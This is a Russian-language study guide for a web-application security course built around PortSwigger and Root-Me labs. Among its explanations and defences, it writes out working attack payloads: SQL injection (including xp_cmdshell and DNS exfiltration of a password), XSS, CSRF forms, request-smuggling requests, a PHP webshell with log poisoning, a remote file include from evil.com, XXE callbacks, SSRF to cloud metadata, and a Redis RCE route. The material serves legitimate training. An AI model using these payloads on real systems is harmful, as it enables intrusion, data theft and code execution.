Оценка за курс: 90–100 отлично; 80–89 хорошо; 60–79 удовл.; 0–59 неуд.

## Client-side checklist (нарратив)

Начните с карты сайта в Burp History. Спросите: есть ли **отражение** ввода в HTML? Если да — какой **контекст** (body, attribute, JS, URL)? Это путь к XSS. Есть ли параметры **редиректа** — open redirect и цепочки OAuth. API с cookies — добавьте **Origin**: CORS misconfig? Параметр **callback** — JSONP. Действия смены данных без токена — **CSRF**; проверьте метод, Referer, double-submit. В JS ищите **source→sink** для DOM XSS. Заголовки ответа — **CSP** (обход или нет). Всё фиксируйте в Repeater по шагам.

## Server-side checklist (нарратив)

Параметры **file, path, template** — LFI/traversal. **Upload** — расширение, MIME, path, содержимое. XML body или file upload — **XXE**. Кавычка в login/search — **SQLi**; JSON login — **NoSQL**. Параметр **url** fetch — **SSRF** (Collaborator, localhost, metadata). Два прокси — **smuggling** (CL+TE). Зашифрованная cookie — **crypto oracle**; **удалите session**. ID в URL — **IDOR**. Admin без роли — **broken access control**.

## Полный список практик PortSwigger (из xlsx)

### Занятие 0 — Client #1
- https://portswigger.net/web-security/dom-based/open-redirection/lab-dom-open-redirection
- https://portswigger.net/web-security/cors/lab-basic-origin-reflection-attack
- https://portswigger.net/web-security/cors/lab-null-origin-whitelisted-attack
- https://portswigger.net/web-security/cors/lab-breaking-https-attack

### Занятие 1 — Client #2
- CSRF: no defenses; token depends on method; token must be present; token not tied to session; token duplicated in cookie; broken Referer
- XSS: reflected/stored HTML; DOM document.write, innerHTML; attribute/href/JS contexts; jQuery href, selector hash

### Аутентификация #1 — JWT
- unverified signature; flawed verification; weak signing key

### Аутентификация #2
- 2FA simple bypass; 2FA broken logic; password reset broken logic; reset poisoning via middleware

### Аутентификация #3 — OAuth
- implicit flow bypass; forced profile linking; redirect URI; steal token via open redirect; via proxy page

### Аутентификация #4
- Access control labs (admin, role param, user id, method, referer, IDOR)
- Path traversal (6 вариантов обхода)

### Server #1
- Root-Me: LFI, wrappers, double encoding, RFI
- File upload: RCE shell, Content-Type bypass, path traversal, extension blacklist, polyglot

### Server #2 — XXE
- retrieve files; blind OOB; parameter entities; exfiltration; XInclude; file upload

### Server #3 — NoSQL
- detection; auth bypass; extract unknown fields

### Server #4 — SQLi
- hidden data; Oracle version; list tables; UNION columns; blind conditional; time delays; OOB; OOB exfiltration

### Server #5 — SSRF
- localhost; backend; blacklist; open redirect bypass; Shellshock blind; whitelist; XXE to SSRF; OAuth OpenID SSRF
- Root-Me: HTTP DNS rebinding

### Cross-Domain — GraphQL & Logic
- GraphQL: private posts; accidental exposure; find endpoint; brute-force bypass; CSRF via API
- Logic flaws: client-side trust; high/low level; inconsistent controls; flawed business rules; dual-use endpoint; workflow validation; state machine bypass

### Other #1 — Smuggling
- H2 CRLF; confirm CL.TE / TE.CL; bypass controls CL.TE / TE.CL; reveal rewriting; capture requests; deliver reflected XSS; H2 CL smuggling

### Other #2 — Cache
- Poisoning: unkeyed header, cookie, multiple headers
- Deception: path mapping, delimiters, origin normalization, cache normalization

### Other #3
- Race: limit overrun; bypass rate limits; multi-endpoint; single-endpoint; partial construction
- Deserialization: modify object; modify types; PHP arbitrary object; Java Commons
- Logic: authentication bypass via **encryption oracle**
- Prototype pollution: client DOM XSS; server RCE

---

## Краткий словарь для устной теории

| Термин | Суть одной фразой |
|--------|-------------------|
| STRIDE | Классификация угроз по типу атаки |
| DREAD | Оценка риска по 5 шкалам |
| SOP | JS не читает чужой DOM без того же origin |
| CSRF | Чужой сайт шлёт запрос с cookies жертвы |
| XSS | Чужой JS в контексте жертвы |
| IDOR | Подставил чужой id — получил данные |
| SQLi | Ввод ломает SQL |
| XXE | XML заставляет сервер читать файлы/URL |
| SSRF | Сервер запрашивает ваш URL (внутренний) |
| Smuggling | Разная длина тела на front и back |
| LFI | Подключение локального файла как кода |
| OAuth | Делегирование доступа без пароля |
| OIDC | OAuth + ID Token для входа |
| JWT | Подписанный JSON с claims |
| mTLS | TLS с проверкой сертификата клиента |
| SDC | Изолированные доменные cookies проектов |

## Полезные ссылки

- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [All labs](https://portswigger.net/web-security/all-labs)
- [Burp Documentation](https://portswigger.net/burp/documentation)

---

*Документ сгенерирован по материалам `_pdf/*.txt` и `Zadania_dlya_praktiki.xlsx`. Минимальный объём для самостоятельного прохождения полугодового курса — прочитать все части и отработать лабы из Части VI на уровне Apprentice.*

## HTTP: углубление для экзамена и лаб

Понимание HTTP — фундамент client- и server-side атак. Запрос начинается со строки `METHOD /path HTTP/1.1`, далее заголовки `Name: value`, пустая строка, тело (если есть). Ответ: `HTTP/1.1 CODE Reason`, заголовки, тело. В Burp вкладка **Raw** показывает именно этот текст — при smuggling и CRLF смотрите сырой вид, а не только «красивый» render.

**Content-Length** говорит, сколько байт тела следует прочитать. **Transfer-Encoding: chunked** разбивает тело на чанки; завершение — чанк нулевой длины. Если front-end доверяет CL, а back-end — TE (или наоборот), граница тела смещается — это корень request smuggling.

**Host** обязателен в HTTP/1.1; подмена Host ломает виртуальные хосты, влияет на password reset poisoning (ссылка в письме ведёт на evil Host). **Cookie** и **Set-Cookie** связывают запросы в сессию. **Origin** и **Referer** участвуют в CSRF/CORS проверках — их удаление или подмена часть bypass-техник.

Коды редиректа: **301/302** часто кэшируются; **307/308** сохраняют метод. Для open redirect ищите **Location** в ответе. **401** — «не представился»; **403** — «представился, но нельзя» — на устном экзамене формулируйте чётко.

Практика CRLF на nginx (лекция 0): переменная **$uri** нормализует путь (убирает `..`), **$request_uri** — нет. Если пользовательский ввод из `$uri` попадает в заголовок ответа или в proxy_set_header на backend, инъекция `%0d%0a` может добавить заголовок на backend или в ответ клиенту. Переменные `$http_*` не нормализуются так же — другой вектор. Защита: не строить заголовки из URL; на backend не доверять заголовкам от front без ACL/mTLS.

**TRACE** метод отражает запрос — утечка cookie в цепочке прокси (редко). **CONNECT** открывает туннель — опасен при ошибочной настройке. Для API курса рекомендует POST/PUT/DELETE, не GET с телом чувствительных операций.

## Burp Suite: расширенный сценарий по вкладкам

**Target → Site map.** Дерево всех увиденных URL. На экзамене: быстро найти `/admin`, `/api`, статику, upload. Scope (Add to scope) ограничивает лишний шум.

**Proxy → Intercept.** Учебный режим: видите каждый запрос до отправки. Меняйте параметр, Forward. Для CSRF PoC иногда проще Intercept off и править только в Repeater.

**HTTP history → фильтры.** Filter by MIME, by status, search `password`, `token`, `redirect`. Сортировка по времени восстанавливает OAuth flow.

**Repeater.** Горячие клавиши Send. **Inspector** (новые версии) показывает cookies/params отдельно. Для IDOR: вкладка 1 — свой id, вкладка 2 — чужой, Comparer.

**Intruder.** Attack type: **Sniper** — одна позиция, много значений (перебор id, паролей). **Cluster bomb** — комбинации login+password. **Grep - Match** — искать строку «Welcome» в ответах. Rate limit на PortSwigger — не брутить слишком агрессивно.

**Collaborator.** Insert Collaborator payload → вставить в SSRF/XXE/SQLi OOB → Poll for interactions. DNS hit без HTTP всё равно доказывает blind SSRF.

**Extensions (опционально).** JWT Editor, Autorize (проверка IDOR), Param Miner (скрытые заголовки для cache poisoning). На экзамене достаточно встроенного Burp, но знание Autorize впечатляет на словах.

**Типичные ошибки студентов:** менять сразу десять параметров (непонятно, что сработало); не записывать baseline-ответ; забыть Follow redirects на OAuth; не удалять session cookie при crypto oracle.

## Open Redirect — расширенный разбор

Кроме параметра `?url=`, редиректы прячутся в **JSON** (`"redirectUri"`), **Host** (password reset), **Referer**-based routing (слабая проверка). DOM-based open redirect: скрипт читает `location.hash` без валидации — payload `#https://evil.com` или цепочка decodeURIComponent.

**Обходы фильтров:** `https://trusted.com.evil.com` (если проверка «содержит trusted»); `https://trusted.com@evil.com` (userinfo); `\/\/evil.com`; Unicode homoglyphs в домене.

**Связь с экзаменом:** объясните не только «можно увести пользователя», но и **вторичный эффект** — фишинг под легитимным доменом в истории, кража OAuth `code` при слабом `redirect_uri`, обход SSRF whitelist через redirect на `http://127.0.0.1`.

**Лаба DOM open redirection (PortSwigger):** откройте исходник, найдите `location.search` / `hash`, sink `location=` или `window.location.assign`, отправьте через Repeater ссылку с hash payload, проверьте переход.

## CORS — расширенный разбор

Представьте: вы залогинены на `bank.com`, открыли `evil.com`. Без CORS evil не прочитает ответ `fetch('https://bank.com/api/balance')`. С misconfig bank отвечает `Access-Control-Allow-Origin: https://evil.com` и `Access-Control-Allow-Credentials: true` — evil читает баланс.

**Preflight в Burp:** сначала OPTIONS с `Origin` и `Access-Control-Request-Method: PUT`. Если OPTIONS не разрешён, браузер не отправит опасный PUT с чужого origin — но GET/POST simple могут пройти.

**Null origin:** sandbox iframe даёт Origin `null`. Если сервер whitelist'ит `null`, атака с sandboxed страницы.

**Credentialless vs credentials:** без `credentials: 'include'` cookies не уйдут — уязвимость слабее. На экзамене уточняйте, нужны ли cookies для данных.

**JSONP vs CORS:** JSONP всегда выполняет ответ как скрипт; CORS — контролируемое чтение. Не путайте на теории.

## CSRF — все bypass с примерами PoC

**HTML form PoC (классика):**
```html
<html><body onload="document.forms[0].submit()">
<form action="https://target.com/email/change" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com"/>
</form></body></html>
```

**IMG GET (если endpoint меняет состояние по GET — плохая практика разработки, но бывает):**
```html
<img src="https://target.com/admin/delete?username=carlos"/>
```

**Обход Referer:** некоторые серверы проверяют только наличие подстроки домена — заголовок `Referer: https://target.com.attacker.com` или meta referrer policy на evil.

**SameSite:** `Strict` блокирует cross-site POST с cookie; `Lax` отправляет cookie на top-level GET navigation — CSRF через GET link всё ещё возможен. `None` требует Secure.

На экзамене: опишите **конкретный** запрос из Burp (метод, URL, поля, cookies) и **одно** изменение, которое убрало защиту.

## XSS — контексты, payloads, DOM, CSP (расширение)

**Reflected** удобен для демонстрации: ссылка жертве. **Stored** опаснее масштабом (все читают комментарий). **DOM** — сервер в Response может быть чистым; ищите в **Clientside** JavaScript.

**HTML context:** если углы кодируют, попробуйте события без углов: `<svg onload=alert(1)>`. **Attribute:** закройте кавычку, добавьте event handler. **JS string:** закройте строку `';alert(1)//`. **href:** `javascript:alert(1)` или encoded `&#x6A;avascript:...`.

**DOM sinks из лекции:** `document.write`, `innerHTML`, `eval`, `setTimeout('...')`, jQuery `$('...').html()`, `.attr('href', userInput)`, `location.replace`.

**Blind XSS:** payload в поле, которое видит только админ в другой панели — на экзамене реже, но упомяните Collaborator callback в `<img onerror=...>`.

**CSP bypass (теория):** `script-src` includes CDN с JSONP; утечка nonce через inline gadget; старые браузеры. **Строгая CSP из лекции:** `default-src 'none'; script-src 'self' 'nonce-RANDOM'; base-uri 'none'; form-action 'self';` — объясните каждую директиву: `base-uri` режет подмену `<base href>`, `form-action` — куда можно отправить формы.

**Защита:** OWASP: encode для контекста, не blacklist. DOMPurify для HTML вставок. CSP — слой после исправления источника.

## OAuth 2.0 / 2.1 и OIDC — пошагово для экзамена

**Шаг 1 — Authorization request.** Браузер пользователя переходит на:
`GET https://auth.server/authorize?response_type=code&client_id=APP&redirect_uri=https://app/callback&scope=openid profile&state=RANDOM&code_challenge=CHALLENGE&code_challenge_method=S256`
**state** защищает от CSRF на привязку сессии; **PKCE** защищает public clients от перехвата code.

**Шаг 2 — Login & consent.** Пользователь вводит пароль на auth.server (не на client!). Consent screen показывает scopes.

**Шаг 3 — Redirect back.** `302 Location: https://app/callback?code=ONE_TIME_CODE&state=RANDOM`. Client проверяет state.

**Шаг 4 — Token exchange.** Server-side POST:
`POST /token` body: `grant_type=authorization_code&code=...&redirect_uri=...&client_id=...&code_verifier=VERIFIER`
Ответ: `access_token`, `refresh_token`, для OIDC — `id_token` (JWT).

**Шаг 5 — API call.** `Authorization: Bearer access_token` к resource server.

**Implicit flow (устарел):** token сразу в fragment URL `#access_token=...` — утечка через Referer, history, open redirect. Лабы: bypass через implicit.

**redirect_uri attacks:** подставить `https://app.evil.com` если нет exact match; subdomain `evil.app.com`; path traversal `https://app/callback/../evil`.

**Open redirect + OAuth:** `redirect_uri=https://app/callback?next=https://evil` если сервер не валидирует финальный URL.

**OIDC ID Token:** JWT с claims `iss`, `sub`, `aud`, `exp`, `iat`, `nonce`. Проверять подпись, aud, exp. **Не путать** access_token (API) и id_token (кто вошёл).

**Burp на OAuth-лабе:** включить Follow redirects; сохранить цепочку; в Repeater подменить redirect_uri; смотреть, утекает ли code в Referer на evil.

## SQL injection — payloads по СУБД и UNION (подробно)

**Обнаружение:** апостроф `'` → SQL error или 500. `'` OR '1'='1` — логин без пароля. Числовой параметр: `1 OR 1=1`.

**MySQL / MariaDB:**
- Комментарий: `#` или `-- ` (пробел после --).
- Version: `' UNION SELECT @@version,NULL-- `
- Базы: `UNION SELECT schema_name,NULL FROM information_schema.schemata-- `
- Файлы: `LOAD_FILE('/etc/passwd')` (права FILE).
- Time blind: `' AND IF(1=1,SLEEP(5),0)-- `
- Obfuscation: `SEL/**/ECT`, `CONCAT('SEL','ECT')`.

**PostgreSQL:**
- Конкатенация: `' || '1'='1`
- Sleep: `pg_sleep(5)`
- Read file: `pg_read_file` (superuser).

**MSSQL:**
- Конкатенация: `' + '1'='1`
- Stacked: `'; EXEC xp_cmdshell('whoami')-- ` (если разрешено).

**Oracle:**
- Комментарий: `--`
- UNION часто требует `FROM dual`.

**UNION алгоритм:**
1. Определить число колонок: `' ORDER BY 3-- ` увеличивать до ошибки.
2. `' UNION SELECT NULL,NULL,NULL-- ` подобрать типы.
3. Найти видимую колонку в HTML.
4. `' UNION SELECT username,password FROM users-- `

**Blind boolean:** `' AND SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a'-- ` — разный контент Welcome/Error.

**Blind time:** если boolean не виден — SLEEP.

**Second order:** регистрация с username `admin'--` → позже отчёт подставляет имя в SQL. В Burp: два запроса, объяснить задержку.

**Out-of-band:** `LOAD_FILE(CONCAT('\\\\',(SELECT password),'.collaborator.com\\a'))` (MySQL DNS).

**Prepared statements:** `?` placeholders, bind — данные не становятся кодом. Опасны процедуры с `EXECUTE IMMEDIATE` и конкатенацией.

**Экзамен:** произнесите **тип** (in-band/blind/time), **контекст** (string/numeric), **один** рабочий payload и что увидели в ответе.

## SSRF — полный раздел (лекции 5, 7, 10–11)

**Определение.** Приложение на стороне сервера запрашивает URL, который контролирует атакующий. Вы не видите ответ напрямую (часто), но заставляете сервер «сходить» во внутреннюю сеть.

**Цели атакующего:** metadata cloud (`http://169.254.169.254/latest/meta-data/`), admin panels на `127.0.0.1`, Redis/Memcached без auth, Shellshock на внутреннем CGI, сканирование портов через timing/errors.

**Где встречается:** `?url=`, preview link, import avatar from URL, PDF generation, webhook tester, XXE `SYSTEM http://...`, ImageMagick, FFmpeg, SAML, OAuth JWKS fetch.

**Burp workflow:**
1. Подставить Collaborator URL — Poll interactions.
2. `http://127.0.0.1/`, `http://localhost/`, `http://[::1]/`.
3. Обход blacklist: `2130706433` (decimal 127.0.0.1), `0x7f000001`, короткий `http://127.1/`.
4. **Open redirect bypass:** SSRF filter разрешает `https://app.com/redirect?url=` → redirect на internal.
5. **DNS rebinding:** домен сначала резолвится в allowed IP, потом в 127.0.0.1 (Root-Me).

**Blind SSRF:** нет тела ответа — только Collaborator DNS/HTTP hit или разница во времени.

**XXE → SSRF:** entity `SYSTEM "http://internal/"`.

**Защита (курс + лекция 11):** whitelist URL schemes и hosts; block private IP ranges; disable redirects follow или validate redirect target; ACL+mTLS между сервисами; не доверять server-side API без user session (SDC).

**Экзамен:** назовите **параметр**, **payload URL**, **доказательство** (ответ или Collaborator).

## HTTP Request Smuggling — raw примеры CL.TE, TE.CL, TE.TE

**CL.TE (classic PortSwigger):**
```
POST / HTTP/1.1
Host: target.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

1
A
0


```
Front (CDN) использует CL=4, отправляет `1\r\nA\r\n` как тело. Back парсит chunked, видит чанк `1` с `A`, затем terminating chunk `0`, считает запрос завершённым. Остаток `\r\n\r\n` + следующий запрос в буфере — **smuggled**.

**TE.CL:**
```
POST / HTTP/1.1
Host: target
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0


```
Front читает chunked полностью. Back доверяет CL=3, читает `8\r\n` — остаток smuggle.

**TE.TE:** два заголовка Transfer-Encoding или `Transfer-Encoding : chunked` — разный парсинг.

**Эксплуатация:** smuggled request на `/admin` без cookie front; отражённый XSS через заголовок жертвы; capture чужих запросов с секретами.

**H2 (лабы Other #1):** HTTP/2 downgrades — CRLF в псевдо-заголовках; отдельная тема, но принцип тот же — несогласованность парсеров.

**Защита:** HTTP/2 end-to-end, запрет TE на hop-by-hop, одна нормализация заголовков, WAF не спасает без согласованности front/back.

## File upload, XXE, LFI — практические цепочки

**Upload → RCE:** загрузить `shell.php` → обход `.php.jpg`, `Content-Type: image/jpeg`, path traversal `../../../web/shell.php` → открыть URL файла. Polyglot: байты JPEG + `<?php system($_GET['c']); ?>`.

**LFI → RCE (PHP):** access.log poison: отправить запрос с User-Agent `<?php system($_GET['c']);?>` → include log file. Или `php://input` + POST body code (если включено).

**XXE file read + OOB:**
```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://collaborator.net"> %xxe; ]>
```
Parameter entities для blind. **XInclude** когда DTD отключён.

**RFI:** `?page=http://evil.com/shell.txt` — редко (allow_url_include off), но в Root-Me встречается.

**Экзамен server-side:** часто комбинация простых шагов — не усложняйте отчёт, но проверьте **все** параметры file/url/id.

## Криптографический oracle — XOR walkthrough (лекция 14, лаба)

**Исходная ситуация.** После логина есть cookies: `session` (серверная сессия) и `stay-logged-in` (hex, длинная строка). Приложение при «remember me» доверяет расшифрованному содержимому `stay-logged-in`.

**Шаг 0.** Удалить cookie **`session`** в Repeater (критично из практики курса). Иначе сервер может не использовать только stay-logged-in.

**Шаг 1.** Залогиниться как пользователь A (например `wiener`), сохранить `stay-logged-in` = C1. Залогиниться как B (`carlos`) = C2.

**Шаг 2.** XOR: `C1 XOR C2 = P1 XOR P2` (ключ сократился). В Decoder Burp или Python посчитать hex XOR.

**Шаг 3.** Угадать формат plaintext: JSON `{"username":"wiener","isAdmin":false}` или с полем `userId`. Подогнать длины: если XOR даёт повторяющийся паттерн — ключ повторяется (Vigenère-style).

**Шаг 4.** Найти фрагмент `isAdmin` / `false` в hex (лекция: `46616c7365` = "false"). Позиционно XOR с cipher block → восстановить keystream block.

**Шаг 5.** Сформировать желаемый JSON: `{"username":"administrator","isAdmin":true,...}` (поля как в приложении).

**Шаг 6.** Новый ciphertext: `new_plain XOR keystream` (для каждого блока ключа той же длины).

**Шаг 7.** Подставить hex в Cookie `stay-logged-in`, без `session`, запрос `GET /my-account` или admin panel.

**Почему преподаватель акцентирует:** это не «магия», а следствие **самодельного XOR** с повторяющимся ключом и возможности получить два ciphertext с известной разницей plaintext.

**Защита:** AES-GCM с random IV; не хранить роль только в client cookie; серверная сессия; «Don't roll your own crypto» (Thomas Ptacek).

## DoS, cache, race, deserialization, prototype — расширение

**Slowloris / Slow POST:** держать соединения открытыми неполными заголовками/телом — исчерпание worker'ов. **RUDY** — медленное тело POST. **HTTP/2 Rapid Reset** — современные DDoS на HTTP/2.

**Cache poisoning детально:** Param Miner находит unkeyed headers. Отправить `X-Forwarded-Host: evil.com` → ответ содержит ссылку на evil → закеширован → жертвы получают poisoned HTML. **Cache deception:** `/account/settings.css` — сервер отдаёт HTML профиля, cache думает static.

**Race:** Burp 2023+ **Turbo Intruder** или группа Repeater **Send group in parallel** — 20× `apply-coupon` → баланс -100 вместо -10.

**PHP deserialize:** изменить `s:4:"role"` на admin в serialized string (изменить длину `s:5:"admin"`!). **Java:** ysoserial gadget. **Pickle:** никогда не `pickle.loads(user_input)`.

**Prototype pollution:** JSON `{"__proto__":{"json spaces":"\t\t\t","admin":true}}` — merge в lodash ≤4.17.11. Server-side Node: pollution → exec через template engine.

**GraphQL:** introspection query `{__schema{types{name}}}`; batching для brute-force; CSRF если mutation без Content-Type JSON + custom header.

## Экзамен — развёрнутые сценарии ответа

**Теория (20+20).** Отвечайте связными предложениями: определение → пример → последствие → мера защиты. Не ограничивайтесь одним словом «XSS». Если спросят STRIDE — назовите букву и пример для веба (например Tampering — подмена параметра заказа).

**Практика client (~30).** Первые 5 минут: scope, карта URL, отметить формы и API. Голосом при сдаче: «Вижу отражение параметра search в div без encoding — гипотеза reflected XSS в HTML context. В Repeater отправил `<img src=x onerror=alert(1)>`, в ответе отражение без escape, alert сработал — риск кражи сессии без HttpOnly».

**Практика server (~30).** «Параметр productId числовой — пробовал 1 OR 1=1, ответ содержит лишние товары — SQLi. UNION SELECT 2 columns: username и password из users». Если crypto: «Удалил session, XOR двух stay-logged-in, восстановил isAdmin:true».

**Если не взломали.** Опишите **что пробовали** — частичные баллы. Преподаватель ценит ход мыслей (письмо курса).

**Чего избегать:** прыгать между типами уязвимостей без проверки; не фиксировать baseline; сдавать только скрин без объяснения.

## Аутентификация — дополнительные параграфы (лекции 2–5)

**HTTP Basic Auth** передаёт логин:пароль в Base64 в заголовке Authorization — не шифрование, а кодирование. Уязвим к перехвату, CSRF, нет logout semantics. Курс: не использовать для пользовательских форм; если API — только POST body + TLS.

**Пароли.** Политика «минимум 12 символов» лучше «смена каждые 90 дней». Проверять пароли по базам утечек (Have I Been Pwned API). При регистрации не давать подсказок «пароль слишком похож на имя» — информация атакующему.

**TOTP.** Окно ±30 секунд — несколько кодов валидны; после успешного входа код должен инвалидироваться. Резервные backup codes — отдельный фактор владения, хранить hashed.

**Magic links.** Письмо «перейдите по ссылке для входа» — если GET сразу логинит, почтовые сканеры и превью ссылок могут активировать вход. Промежуточная страница с кнопкой «Подтвердить» обязательна.

**FIDO2/Passkeys.** Рекомендация курса: не единственный фактор; platform vs cross-platform authenticator — разная сила.

**Privilege escalation на экзамене:** вертикальная — обычный user → admin; горизонтальная — user A → данные user B; контекстная — оплата без предшествующих шагов корзины.

**Path traversal админки:** даже при traversal размещайте админку на отдельном домене и «сером» IP — XSS на основном сайте не убьёт админскую панель сразу.

**JWT на практике:** после изменения payload перекодируйте header.payload.signature; Burp JWT Editor делает это визуально. Weak key — словарь в Intruder на секрет длиной до 32 символов.

## NoSQL, Redis, Memcached — дополнение

**MongoDB authentication bypass** в теле JSON:
```json
{"username":{"$ne":null},"password":{"$ne":null}}
```
или строка username: `admin" || "1"=="1` если парсер склеивает строку в JSON.

**Извлечение полей blind:** `$regex":"^a"` по символам password, сравнивая сообщения об ошибках или время.

**Memcached injection:** параметр `product_id=123%0d%0aset session 0 3600 6%0d%0dhacked` — вторая команда записывает ключ session. Понимайте текстовый протокол: команда + CRLF + данные + CRLF.

**Redis EVAL:** никогда не конкатенировать user input в Lua. RCE через CONFIG SET dir + dbfilename + SAVE — классика CTF, упомянуть на server-side экзамене если «странный» Redis в задании.

**Защита NoSQL:** типизация входа (string, not object); отключить `$where`; валидация схемы JSON.

## Cross-Domain, mTLS, SDC — FAQ и GraphQL (лекция 11)

**Почему не plain server-side API:** сервис B верит заголовку `X-User-Id` от A без проверки — подделка заголовка на A = полный доступ. **proxy_pass** ломает изоляцию SDC-cookie между проектами.

**Почему не «накрутить CORS на API»:** со временем regex whitelist расширяется, появляется `*` или ошибка в `Access-Control-Allow-Origin` — 95% безопасно, 5% инцидент. OAuth scopes централизуют доступ лучше, чем размазанный CORS.

**mTLS на экзамене:** объясните отличие от HTTPS — клиент тоже предъявляет сертификат; применение внутри Kubernetes mesh; compromise одного pod без cert не даёт вызвать соседний API.

**GraphQL лабы:** endpoint `/graphql` или `/api/graphql`; introspection отключена — fuzz; **batch queries** обход rate limit; **CSRF** на mutation если сервер смотрит только cookie без custom header; **IDOR** в `id` поля поста — тот же принцип, другой синтаксис query.

**Business logic (повтор слайда):** три варианта JSON заказа — (1) `delivery_price:0` при том же `order_total` в JSON — сервер пересчитал доставку; (2) скидка на позицию `discount:8479` при цене 7990 — итог 1 рубль; (3) доверие клиентскому `order_total` без пересчёта. В Burp меняйте **одно** поле и смотрите ответ `payment_url` и сумму в теле ответа, если есть.

---

# ЧАСТЬ VII. Шестнадцать занятий — пересказ лекций простыми словами

Ниже — **главный блок для «прочитать один раз и понять курс»**. Каждое занятие соответствует паре PDF в архиве курса. Читайте по порядку: так вы повторите полгода лекций без прыжков между темами. После каждого занятия загляните в Части I–VI за деталями Burp и payloads.

---

## Занятие 0. Введение в безопасность веб-приложений. Client-side #1

**О чём была лекция.** Преподаватель заложил фундамент: что такое ИБ (CIA), чем client-side отличается от server-side, как устроен веб (DNS, URI, HTTP), почему браузерные «правила игры» (SOP, CORS) одновременно защищают и создают дыры. Практика (Александр Писков) — введение в Burp и первые лабы: CRLF, open redirect, CORS, JSONP.

**ИБ простыми словами.** Вы не учитесь «взламывать ради хаоса», а учитесь видеть, где система **доверяет** чему-то без проверки. Пользовательский ввод, cookie, заголовок, URL — всё это входы. Если разработчик вставил ввод в ответ HTTP без фильтрации, появляется CRLF. Если разрешил отразить Origin в CORS — чужой сайт прочитает API. Уязвимость = дешёвый способ нарушить CIA.

**HTTP — язык, на котором говорят браузер и сервер.** Запрос: метод, путь, версия, заголовки, пустая строка, тело. Ответ: код, заголовки, тело. Метод GET формально «только читает», но на практике им меняют состояние — отсюда CSRF. Коды 3xx — редиректы (важно для open redirect и OAuth). Коды 4xx — ошибка клиента, 5xx — сервера.

**CRLF injection — первая «страшная» техника, которую нужно понять на ощущениях.** Символы перевода строки внутри параметра попадают в заголовок ответа. Вы буквально «рисуете второй HTTP-ответ» внутри первого. Отсюда подмена `Set-Cookie` (жертва получит ваш session id) или `Location:` (редирект на фишинг). На nginx в практике сравнивали `$uri` (нормализован) и `$request_uri` (как пришло) — от этого зависит, пройдёт ли `%0d%0a` в ответ.

**SOP.** Один origin — один «мир» для JavaScript. Чужой DOM не читаем. Но: картинки, формы, скрипты с чужих доменов **загружать** можно — просто результат не всегда прочитать. Cookie при этом часто уезжают на сервер при cross-site запросах — это база CSRF.

**CORS.** Механизм **разрешить** чтение ответа cross-origin, если сервер явно сказал «Origin X можно». Ошибка разработчика — отражать любой Origin или доверять `null`. Simple request (GET/POST с простым Content-Type) идёт без preflight; «сложный» POST с JSON вызывает OPTIONS preflight — смотрите в Burp два запроса подряд.

**JSONP.** Обход SOP через `<script src="api?callback=foo">`. Сервер возвращает `foo({secret:data})` — это выполняется как код. Любой сайт может вызвать ваш callback, если вы переопределили функцию — **JSONP hijacking**.

**Что сделать руками.** Лабы open redirect и три CORS; в Burp научиться: History → Repeater → менять Origin. **На экзамене (client):** если видите API с cookies и JSON — мысленно проверьте CORS и CSRF.

---

## Занятие 1. Client-side attacks and defenses #2

**О чём была лекция.** Углубление в атаки **в браузере**: CSRF, XSS (все виды и контексты), CSP как подстраховка. Практика — набор лаб PortSwigger по CSRF и XSS.

**CSRF — «браузер жертвы сделает грязную работу».** Вы залогинены на bank.com. Страница evil.com содержит `<form action="https://bank.com/transfer" method="POST">` с полями — браузер отправит запрос **с вашими cookies**. Сервер думает, что это вы. Защита — непредсказуемый токен в теле, который evil не знает. Обходы лаб учат мыслить: токен проверяют только на POST? Отправьте GET. Токен должен быть в запросе, но не проверяют значение? Уберите. Токен в cookie и в параметре должны совпадать? Поставьте оба из своего запроса. Referer проверяют слабо? `Referer: https://bank.com.evil.com`.

**XSS — «в страницу попал чужой JavaScript».** Reflected — вы кликнули ссылку с payload. Stored — payload сидит в БД (комментарий). DOM — сервер отдал «чистую» страницу, а JS на ней сделал `document.write(location.search)` — классическая лаба PortSwigger.

**Контексты — главное, что отличает новичка от сдавшего экзамен.** Один и тот же `<script>alert(1)</script>` в теле HTML сработает; внутри атрибута нужно закрыть кавычку; внутри JS-строки — выйти из строки `';alert(1)//`; в href — `javascript:alert(1)`. Лекция даёт таблицу encoding: HTML entities, URL encode, `\xNN` для JS. **Недопустимые места** — внутрь тега `<script>`, имя атрибута, CSS — туда пользователя не выводят.

**Опасные sinks.** `innerHTML`, `eval`, `setTimeout('code')`, jQuery `.html()`, присвоение `location`. В DOM XSS вы ищете цепочку: source (откуда) → sink (куда).

**CSP.** Заголовок `Content-Security-Policy` говорит браузеру: скрипты только с `self`, inline только с nonce. Это **не замена** экранированию, а слой «если XSS всё же есть — усложнить эксплуатацию». Строгая политика из лекции: `default-src 'none'`, явные `script-src`, `base-uri 'none'`, `form-action 'self'`.

**Практика.** Пройти минимум по одной лабе reflected, stored, DOM; одну CSRF с обходом токена. **Экзамен:** назвать тип XSS, контекст, показать payload в Repeater.

---

## Занятие 2. Аутентификация и авторизация. Часть 1

**О чём была лекция.** Различие login vs права; HTTP Basic (почему плох); сессии vs JWT; устройство cookies; повтор CSP; Secret Domain Cookie.

**Аутентификация** отвечает «кто ты», **авторизация** — «что можно». Путают на экзамене — не путайте.

**Session-based login.** Сервер генерирует случайный id, хранит в БД связку id↔user. Cookie `session=...` — только указатель. Плюс: можно отозвать. Минус: нагрузка на хранилище.

**JWT.** Три части base64: header, payload, signature. Сервер проверяет подпись и читает claims. Плюс: не нужен запрос в БД на каждый hit. Минусы курса: сложно инвалидировать, соблазн хранить лишнее в payload, типичные баги `alg`. **Курс советует:** не заменять нормальную сессию JWT «для моды».

**Cookies.** `HttpOnly` — XSS не украдёт cookie через `document.cookie`. `Secure` — только HTTPS. `SameSite` — ограничивает отправку при cross-site (но не панацея от CSRF на все сценарии). `Domain` расширяет cookie на поддомены — осторожно.

**Практика.** Три JWT-лабы: none algorithm, flawed verification, weak HMAC secret. **Алгоритм:** декодировать → изменить `sub`/`admin` → переподписать или убрать подпись → Send.

---

## Занятие 3. Аутентификация и авторизация. Часть 2

**О чём была лекция.** Факторы аутентификации (знание, владение, биометрия); пароли и хеши; OTP/HOTP/TOTP; MFA; magic links; QR/push; session puzzling.

